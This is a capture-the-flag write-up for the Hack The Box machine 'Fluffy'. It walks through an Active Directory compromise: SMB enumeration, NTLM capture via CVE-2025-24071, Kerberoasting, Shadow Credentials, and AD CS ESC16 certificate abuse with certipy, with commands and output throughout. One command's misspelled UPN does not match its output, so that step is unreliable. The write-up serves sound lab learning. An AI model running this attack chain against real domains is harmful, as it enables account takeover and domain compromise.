---
title: "HTB Fluffy - Writeup"
date: 2026-12-02
summary: "SMB share enumeration, CVE-2025-24071, Shadow Credentials and AD CS ESC16."
category: "Hack The Box"
os: "Windows"
difficulty: "Easy"
tags: ["Active Directory", "SMB", "Shadow Credentials", "AD CS", "ESC16"]
status: "retired"
draft: false
---

![Fluffy machine icon](../../images/fluffy/machine-icon.png)

## Enumeration

I started with the supplied `j.fleischman` account and scanned the target.

```bash
nmap 10.129.53.118 -Pn -sV -p- -T 5
nmap 10.129.53.118 -Pn -sVC -p53,88,139,389,445,464,593,636,3268,3269,5985,9389,49689
```

```text
Nmap scan report for 10.129.53.118
Host is up (0.11s latency).
Not shown: 65516 filtered tcp ports (no-response)
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-08-26 20:32:14Z)
139/tcp   open  netbios-ssn    Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf        .NET Message Framing
<snip>
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```


## SMB share enumeration

Using the supplied credentials, I enumerated the SMB shares.

```bash
smbclient --user=fluffy.htb/j.fleischman%'<redacted>' -L '//10.129.53.118/IT'
```

```text
Sharename           Type    Comment
---------           ----    -------
ADMIN$              Disk    Remote Admin
C$                  Disk    Default share
IPC$                IPC     Remote IPC
IT                  Disk
NETLOGON            Disk    Logon server share
SYSVOL              Disk    Logon server share
```

The `IT` share stood out from the default shares. I connected and inspected its contents.

```text
smb: \> ls
  .                                     D         0    Mon May 19 14:27:02 2025
  ..                                    D         0    Mon May 19 14:27:02 2025
  Everything-1.4.1.1026.x64             D         0    Fri Apr 18 15:08:44 2025
  Everything-1.4.1.1026.x64.zip         A   1827464    Fri Apr 18 15:04:05 2025
  KeePass-2.58                          D         0    Fri Apr 18 15:08:38 2025
  KeePass-2.58.zip                       A   3225346    Fri Apr 18 15:03:17 2025
  Upgrade_Notice.pdf                    A    169963    Sat May 17 14:31:07 2025
```

I downloaded all three files. The upgrade notice identified several vulnerabilities that had not yet been addressed.

![IT upgrade notice listing recent CVEs](../../images/fluffy/01-upgrade-notice.png)

## Initial access through credential exposure

Two vulnerabilities stood out during my research: CVE-2025-24996 and CVE-2025-24071. I focused on CVE-2025-24071 because Windows Explorer can process a crafted library file and attempt authentication to a remote SMB resource when an archive is extracted.

```Text
CVE-2025-24996 : Critical
    - Windows NTLM Hash Disclosure / Spoofing
        - A path traversal vulnerability in Windows NTLM that enables unauthorized attackers to perform spoofing attacks over a network.
```

```Text
CVE-2025-24071 : Critical
    - Windows File Explorer NTLM Hash Leak
        - The vulnerability resides in how Windows Explorer handles `.library-ms` files within archives. When a specially crafted `.library-ms` file containing an SMB path is compressed in a RAR/ZIP archive and extracted, Windows Explorer automatically parses it due to its built-in indexing and preview mechanism. An unauthenticated attacker can exploit this by constructing RAR/ZIP files with a malicious SMB path . upon decompression, this triggers an SMB authentication request, potentially exposing the user's NTLM hash
```

I tested the issue using the CVE-2025-24071 PoC and monitored the responder's output. After placing the test archive in the IT share, an incoming connection exposed a NetNTLMv2 challenge-response for `p.agila`.

```text
<snip>
[*] Version: Responder 3.2.2.0
[*] Author: Laurent Gaffie, <lgaffie@secorizon.com>
[+] Listening for events...
[SMB] NTLMv2-SSP Client   : 10.129.53.118
[SMB] NTLMv2-SSP Username : FLUFFY\p.agila
[SMB] NTLMv2-SSP Hash     : p.agila::FLUFFY:83d23xxxxxxxxxxx:50428xxxxxxxxxxxxxxxxxxxxxxxxxxx:01010<snip>
```

I tested the captured challenge-response offline using Hashcat mode 5600. The password was recovered, giving me another domain account. The challenge-response is not the same as the account's NT hash.

## BloodHound and group permissions

I imported the domain information into BloodHound. The graph showed that `p.agila` was a member of `Service Account Managers`, which had `GenericAll` over the `Service Accounts` group. The graph showed that the control was indirect rather than a direct membership in Service Accounts.

![Membership and GenericAll control over Service Accounts](../../images/fluffy/02-group-control.png)

The `Service Accounts` group had `GenericWrite` over `CA_SVC`, `LDAP_SVC` and `WINRM_SVC`.

![GenericWrite relationships over three service accounts](../../images/fluffy/03-service-account-permissions.png)

I first checked the group with `net rpc group members`, which lists group members rather than adding them. I then used bloodyAD, which confirmed that `p.agila` had been added to the Service Accounts group. This gave me the relevant object-write rights.

## Failed targeted Kerberoasting attempts

I first tried targeted Kerberoasting against `CA_SVC`. we can use either `targetedKerberoast.py`.

```text
[+] CA_SVC's servicePrincipalName has been updated
<snip>
ServicePrincipalName  Name    MemberOf                                   PasswordLastSet             LastLogon
--------------------  ------  -----------------------------------------  --------------------------  --------------------------
fake/spn              ca_svc  CN=Service Accounts,CN=Users,DC=fluffy,DC=htb  2025-04-17 16:07:50.136701  2025-05-21 22:21:15.969274
[-] CCache file is not found. Skipping...
$krb5tgs$23$*ca_svc$FLUFFY.HTB$fluffy.htb/ca_svc*$df11exxxxxxxxxxxxxxxxxxxxxxxxxxx$<snip>
```

The offline password test did not recover the password. I tried the same approach against `WINRM_SVC`, but that ticket did not produce a password either.

```text
[+] WINRM_SVC's servicePrincipalName has been updated
<snip>
ServicePrincipalName  Name       MemberOf
fakee/spn             winrm_svc  CN=Service Accounts,CN=Users,DC=fluffy,DC=htb
[-] CCache file is not found. Skipping...
$krb5tgs$23$*winrm_svc$FLUFFY.HTB$fluffy.htb/winrm_svc*$8b132xxxxxxxxxxxxxxxxxxxxxxxxxxx$<snip>
```

## Shadow Credentials

Since the accounts were writable, I investigated Shadow Credentials as an alternative to password recovery. This technique relies on the ability to modify the target's key credential attribute and use certificate-based Kerberos authentication.

```bash
certipy shadow auto -u p.agila@fluffy.htb -p '<redacted>' -account ca_svc -dc-ip 10.129.53.118 -dc-host DC01.fluffy.htb

certipy shadow auto -u p.agila@fluffy.htb -p '<redacted>' -account winrm_svc -dc-ip 10.129.53.118 -dc-host DC01.fluffy.htb
```

I tested this first against `ca_svc`.

```text
[*] Authenticating as 'ca_svc' with the certificate
<snip>
[*] Got TGT
[*] Saving credential cache to 'ca_svc.ccache'
[+] Attempting to write data to 'ca_svc.ccache'
[+] Data written to 'ca_svc.ccache'
[*] Wrote credential cache to 'ca_svc.ccache'
[*] Trying to retrieve NT hash for 'ca_svc'
[*] Restoring the old Key Credentials for 'ca_svc'
[*] Successfully restored the old Key Credentials for 'ca_svc'
[*] NT hash for 'ca_svc': ca0f4xxxxxxxxxxxxxxxxxxxxxxxxxxx
```

The same process succeeded for `winrm_svc`.

```text
<snip>
[*] Saving credential cache to 'winrm_svc.ccache'
[*] Trying to retrieve NT hash for 'winrm_svc'
[*] Restoring the old Key Credentials for 'winrm_svc'
[*] Successfully restored the old Key Credentials for 'winrm_svc'
[*] NT hash for 'winrm_svc': 33bd0xxxxxxxxxxxxxxxxxxxxxxxxxxx
```

I now had the two account hashes needed to investigate the certificate infrastructure and the WinRM service account.

## AD CS enumeration and ESC16

`ca_svc` was a member of Cert Publishers. I used Certipy to enumerate the certificate authority and templates with that account. The CA configuration was the important part of the output.

```bash
certipy find -u ca_svc@fluffy.htb -hashes :ca0fxxxxxxxxxxxxxxxxxxxxxxxxxxxx -dc-ip 10.129.53.118 -dc-host DC01.fluffy.htb -stdout
```

```text
Certificate Authorities
  0
    CA Name                             : fluffy-DC01-CA
    DNS Name                            : DC01.fluffy.htb
<snip>
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Disabled Extensions                 : 1.3.6.1.4.1.311.25.2
<snip>
        Enroll                          : FLUFFY.HTB\Cert Publishers
                                          FLUFFY.HTB\Administrators
        Read                            : FLUFFY.HTB\Administrators
    [!] Vulnerabilities
      ESC16                             : Security Extension is disabled.
    [*] Remarks
      ESC16                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details.
```

The disabled extension is the SID security extension. Its absence can allow weaker certificate-to-account mapping when the other conditions for ESC16 are present. I then checked the User template.

```text
    Template Name                       : User
    Display Name                        : User
    Certificate Authorities             : fluffy-DC01-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : False
    Certificate Name Flag               : SubjectAltRequireUpn
                                          SubjectAltRequireEmail
                                          SubjectRequireEmail
                                          SubjectRequireDirectoryPath
<snip>
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
<snip>
    Permissions
      Enrollment Permissions
        Enrollment Rights               : FLUFFY.HTB\Domain Admins
                                          FLUFFY.HTB\Domain Users
                                          FLUFFY.HTB\Enterprise Admins
<snip>
```

The combination of CA enrollment permissions, the User template and the missing SID extension provided the escalation path. So we temporarily changed the service account UPN, requested a certificate with the Administrator identity, restored the original UPN and then validated the resulting certificate.

Changing cz_svc's UPN to Administrator@fluffy.htb
```bash
certipy account update -user ca_svc -upn Adminsitrator@fluffy.htb -u ca_svc@fluffy.htb -hashes ':ca0f4xxxxxxxxxxxxxxxxxxxx' -ca fluffy-DC01-CA -dc-ip 10.129.53.118 -dc-host DC01.fluffy.htb

 
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Updating user 'ca_svc':
    userPrincipalName                   : Administrator@fluffy.htb
[*] Successfully updated 'ca_svc'
```

Requesting a certificate now with the new UPN
```bash
certipy req -u ca_svc@fluffy.htb -hashes ':ca0f4xxxxxxxxxxxxxxxxxxxx' -ca fluffy-DC01-CA -template User -target DC01.fluffy.htb -dc-ip 10.129.53.118 -sid S-1-5-21-497550768-2797716248-2627064577-500
```

```text
[*] Request ID is 25
[*] Successfully requested certificate
[*] Got certificate with UPN 'Administrator@fluffy.htb'
[*] Certificate has no object SID
[*] Saving certificate and private key to 'administrator.pfx'
[+] Attempting to write data to 'administrator.pfx'
[+] Data written to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

```bash
certipy account update -user ca_svc -upn ca_svc@fluffy.htb -u ca_svc@fluffy.htb -hashes ':ca0f4xxxxxxxxxxxxxxxxxxxx' -dc-ip 10.129.53.118 -dc-host DC01.fluffy.htb
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Updating user 'ca_svc':
    userPrincipalName                   : ca_svc@fluffy.htb
[*] Successfully updated 'ca_svc'
```

I restored `ca_svc` to its original UPN before authenticating with the certificate.

```text
[*] Certificate identities:
[*]     SAN UPN: 'Administrator@fluffy.htb'
[*] Using principal: 'administrator@fluffy.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@fluffy.htb': aad3bxxxxxxxxxxxxxxxxxxxxxxxxxxx:8da83xxxxxxxxxxxxxxxxxxxxxxxxxxx
```

## Domain compromise

I authenticated through Evil-WinRM as Administrator in the lab and accessed both flags.
